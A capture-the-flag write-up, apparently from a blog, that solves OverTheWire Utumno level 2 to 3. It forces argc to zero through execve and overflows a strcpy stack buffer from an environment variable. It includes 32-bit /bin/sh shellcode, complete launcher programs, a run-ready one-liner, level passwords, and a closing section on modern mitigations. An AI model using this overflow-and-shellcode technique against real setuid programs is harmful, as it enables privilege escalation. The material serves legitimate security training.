---
title: "OverTheWire Utumno — Level 2 → 3"
description: "A step by step tutorial for OverTheWire Utumno Level 2 → 3."
pubDate: "2024-12-29"
slug: "overTheWire-Utumno-Level-2-to-3"
category: "Reverse Engineering"
series: "utumno"
seriesOrder: 3
difficulty: "Advanced"
tags: ["overthewire", "reverse-engineering", "pwn", "buffer-overflow", "shellcode", "gdb", "xor"]
officialUrl: "https://overthewire.org/wargames/utumno/utumno3.html"
comments: true
readingTime: 7
---

## Login

Use the password from **Level 1 → 2**:

```bash
ssh utumno2@utumno.labs.overthewire.org -p 2227
# password: ceewaceiph
```

Then move to the game folder:

```bash
cd /utumno
```

---

## Task

Binary: **`/utumno/utumno2`**

* Running it prints only: `Aw..` and exits.
* Disassembly shows a **weird argc check** and a **copy from `envp`** into a small stack buffer using `strcpy`.
* Goal: bypass the `Aw..` early-exit, then **overflow the stack via an environment variable**, redirecting execution to our **/bin/sh shellcode**.

---

## A Little Bit of Theory: `execve()`, Process Startup, and Stack Layout

When you run a program from a shell like `bash`, the shell calls `execve(pathname, argv, envp)` and passes `argv[0] = pathname` by convention. Inside the Linux kernel (`load_elf_binary` and `create_elf_tables`), the kernel builds the initial user-space stack from high addresses downward before handing control to the dynamic linker and `_start`:

```text
High addresses
  +-----------------------------------+
  | Argument & environment strings    |  <- NUL-terminated strings (argv[], envp[])
  +-----------------------------------+
  | NULL                              |  <- end of envp[]
  | envp[0], envp[1], ... envp[9] ... |  <- array of char* pointers
  +-----------------------------------+
  | NULL                              |  <- end of argv[]
  | argv[0], ...                      |  <- omitted when argv == NULL
  +-----------------------------------+
  | argc                              |  <- 0 if execve(..., NULL, envp)
  +-----------------------------------+  <- initial ESP at _start
Low addresses
```

Because `argc` is simply the count of non-NULL entries in `argv`, calling `execve("/utumno/utumno2", NULL, envp)` from a C wrapper sets `argc = 0`—a state you cannot trigger directly from an interactive shell without `exec -a` tricks (which still keep `argc >= 1`).

Inside `main` on 32-bit x86 (System V i386 ABI), arguments sit above the saved frame pointer (`EBP`) and saved return address (`EIP`), while local variables sit below `EBP`:

```text
  [ EBP + 0x0c ]  pointer array (envp base in this frame)
  [ EBP + 0x08 ]  argc (must equal 0)
  [ EBP + 0x04 ]  saved EIP (return address)   <-- overwritten at byte 24
  [ EBP + 0x00 ]  saved EBP
  [ EBP - 0x0c ]  dst (12-byte local buffer)   <-- strcpy writes upward from here
```

Notice the offset math: `envp + 0x28` advances by `40` bytes (`10 * 4`-byte pointers on 32-bit x86), selecting `envp[9]`. Because `strcpy` stops only at a `0x00` byte, any string in `envp[9]` longer than the local frame allocation overwrites `saved EBP` and `saved EIP`. Meanwhile, all environment strings (including `envp[8]`) remain parked at higher stack addresses, making `envp[8]` a convenient staging area for code when the stack is marked executable.

Note also how SUID execution works at the VFS layer: `/utumno/utumno2` has the setuid bit owned by `utumno3`. When our wrapper calls `execve()`, the kernel transitions `euid` to `utumno3` so the spawned shell inherits permissions to read `/etc/utumno_pass/utumno3`. Under `gdb` or `strace`, however, Linux drops SUID privilege escalation for unprivileged callers (`ptrace` safety), so debugging runs execute as `utumno2` and stack addresses can shift slightly compared to a direct shell run.

---

## Source Code / Disassembly Notes

Before opening `gdb`, you can inspect the binary statically with `objdump -d -M intel /utumno/utumno2 | less` to locate `main` and `strcpy@plt`, or run `readelf -l /utumno/utumno2` to inspect the `GNU_STACK` program header—confirming `RWE` (Read/Write/Execute) permissions on the stack segment.

From `gdb`:

```
main:
  cmp  [ebp+0x8], 0x0          ; if (argc == 0) continue, else print "Aw.." and exit
  je   <take_env_branch>
  puts("Aw.."); exit(1)

<take_env_branch>:
  mov  eax, [ebp+0xc]          ; eax = envp
  add  eax, 0x28               ; skip to the 10th pointer (index 9)
  mov  eax, [eax]              ; eax = envp[9]
  push eax                     ; src
  lea  eax, [ebp-0xc]          ; dst = small local buffer
  push eax
  call strcpy                  ; strcpy(dst, envp[9]) → overflow
  ...
  ret
```

**Key observations:**

* Program only proceeds if **`argc == 0`** (which is never true for a normal exec).
* It then copies **`envp[9]`** (the 10th environment string) into a **12-byte stack buffer** with **`strcpy`** → classic overflow.
* We’ll launch the program via **`execve()`** with **`argv = NULL`** to force `argc==0`, and craft `envp` so that:

  * `envp[9]` contains the **EIP-smashing payload**.
  * Another `envp[k]` holds a **NOP sled + `/bin/sh` shellcode** we can jump to.

---

## Exploitation Steps

### 1) Force `argc == 0` and control `envp`

Write a tiny launcher that calls `execve("/utumno/utumno2", NULL, envp)`:

```c
// execve.c
#include <unistd.h>
int main(void) {
    char *envp[] = { "", "", "", "", "", "", "", "", "",
                     "AAAABBBBCCCCDDDDEEEEFFFFAAAA",
                     NULL };
    execve("/utumno/utumno2", NULL, envp);
    return 0;
}
```

Compile and run:

```bash
gcc -m32 -static execve.c -o execve
./execve
# Segmentation fault (expected)
```

`strace`/`gdb` show EIP control; \~24 bytes reach the return address (you’ll see `0x45454545` if you use `'E'` padding).

---

### 2) Stage shellcode in another env var

We don’t have much room in the overflow string, so put the shellcode in a **separate env var** (with a small NOP sled), and make the overflow overwrite the return address to **jump into it**.

32-bit `/bin/sh` shellcode:

```asm
; shell.asm (32-bit)
global _start
section .text
_start:
    xor eax, eax
    push eax
    push 0x68732f2f
    push 0x6e69622f
    mov ebx, esp
    push eax
    mov edx, esp
    push ebx
    mov ecx, esp
    mov al, 0xb
    int 0x80
```

Assemble + link + extract bytes (one typical pipeline):

```bash
nasm -f elf32 shell.asm
ld -m elf_i386 -s -o shell shell.o
objdump -d ./shell.o | grep '[0-9a-f]:' | grep -v 'file' \
 | cut -f2 -d: | cut -f1-6 -d' ' | tr -s ' ' | tr '\t' ' ' \
 | sed 's/ $//g' | sed 's/ /\\x/g' | paste -d '' -s | sed 's/^/"/' | sed 's/$/"/g'
# -> "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x89\xe2\x53\x89\xe1\xb0\x0b\xcd\x80"
```

---

### 3) Build the final launcher

* `envp[8]` (or any slot you like) → **NOP sled + shellcode**
* `envp[9]` → **overflow string** ending with the **little-endian return address** pointing into the sled

Example (addresses from the provided run):

```c
// code.c
#include <unistd.h>
int main(void) {
    char *envp[] = {
        "", "", "", "", "", "", "", "",
        /* NOP sled + shellcode */
        "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90"
        "\x90\x90\x90\x90\x90\x90\x90\x90"
        "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3"
        "\x50\x89\xe2\x53\x89\xe1\xb0\x0b\xcd\x80",
        /* overflow (24 bytes to EIP) + RET = 0xffffdfb0 */
        "AAAABBBBCCCCDDDD\xb0\xdf\xff\xff",
        NULL
    };
    execve("/utumno/utumno2", NULL, envp);
    return 0;
}
```

Compile and run:

```bash
gcc -m32 -static code.c -o code
./code
$ whoami
utumno3
$ cat /etc/utumno_pass/utumno3
zuudafiine
```

**Why `0xffffdfb0`?** In this run, `gdb` showed the sled around `0xffffdfb0`:

```
x/200x $esp
...
0xffffdfa0: 0x90909000 0x90909090 0x90909090 0x90909090
0xffffdfb0: 0x90909090 0x90909090 0x50c03190 0x732f2f68
...
```

We simply return into the sled.

---

## Password

From my run:

```
zuudafiine
```

---

## Quick One-liner

```bash
cd /tmp && mkdir -p u2 && cd u2 && cat > code.c <<'EOF'
#include <unistd.h>
int main(void){
  char *envp[] = {
    "", "", "", "", "", "", "", "",
    "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90"
    "\x90\x90\x90\x90\x90\x90\x90\x90"
    "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3"
    "\x50\x89\xe2\x53\x89\xe1\xb0\x0b\xcd\x80",
    "AAAABBBBCCCCDDDD\xb0\xdf\xff\xff",
    NULL};
  execve("/utumno/utumno2", NULL, envp);
  return 0;
}
EOF
gcc -m32 -static code.c -o code && ./code && whoami && cat /etc/utumno_pass/utumno3
```

---

## Troubleshooting

* **Still seeing “Aw\..” and exit?** You didn’t force `argc==0`. Launch via a helper `execve()` with **`argv = NULL`**.
* **No crash / no EIP control?** Ensure `envp[9]` contains at least **24 bytes** before your 4-byte return address (little-endian).
* **Shellcode doesn’t run?**

  * Make sure your **return address points into the NOP sled** (confirm with `gdb x/200x $esp`).
  * Avoid bad bytes in environment strings.
  * Use more NOPs if needed; adjust the address a little (±0x10).
* **32-bit toolchain errors?** Compile with **`-m32`** and assemble with **`-f elf32`**.
* **Stack address mismatch outside `gdb`?** `gdb` injects extra environment variables (such as `LINES` and `COLUMNS`) and may alter `argv[0]` expansion, shifting stack addresses by tens of bytes. Inspect `env` in both contexts or widen the NOP sled.

---

## Why This Bug Class Disappears on Modern Linux

Three independent layers neutralize this entire class of vulnerability on contemporary distributions:

1. **Kernel `argc == 0` hardening:** Following CVE-2021-4034 (PwnKit), modern Linux kernels (`fs/exec.c`) and `glibc` (`__libc_start_main`) reject or safely handle `execve()` invocations with empty `argv` (`argc == 0`), preventing SUID binaries from being driven into unexpected `argc == 0` code paths.
2. **Compiler & linker protections:** Building with `-fstack-protector-strong` places a random stack canary between `[ebp-0xc]` and `[ebp]`, aborting before `ret` if `strcpy` overflows the local buffer. Replacing `strcpy` with bounded primitives (`snprintf`, `strlcpy`, or explicit length checks) eliminates the root cause in source code.
3. **OS memory protections (`NX` + `ASLR`):** Modern binaries mark `GNU_STACK` as non-executable (`RW` without `E`), causing CPU hardware (`NX` bit) to fault immediately if `EIP` jumps into an environment variable on the stack. Full ASLR (`randomize_va_space = 2`) also randomizes the stack base on every `execve()`, preventing static guesses like `0xffffdfb0`.

---

**Congrats 🎉** You exploited an **envp-based stack overflow** gated by an **argc==0** trick—great prep for more advanced stack games!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/automation/sui.gif)
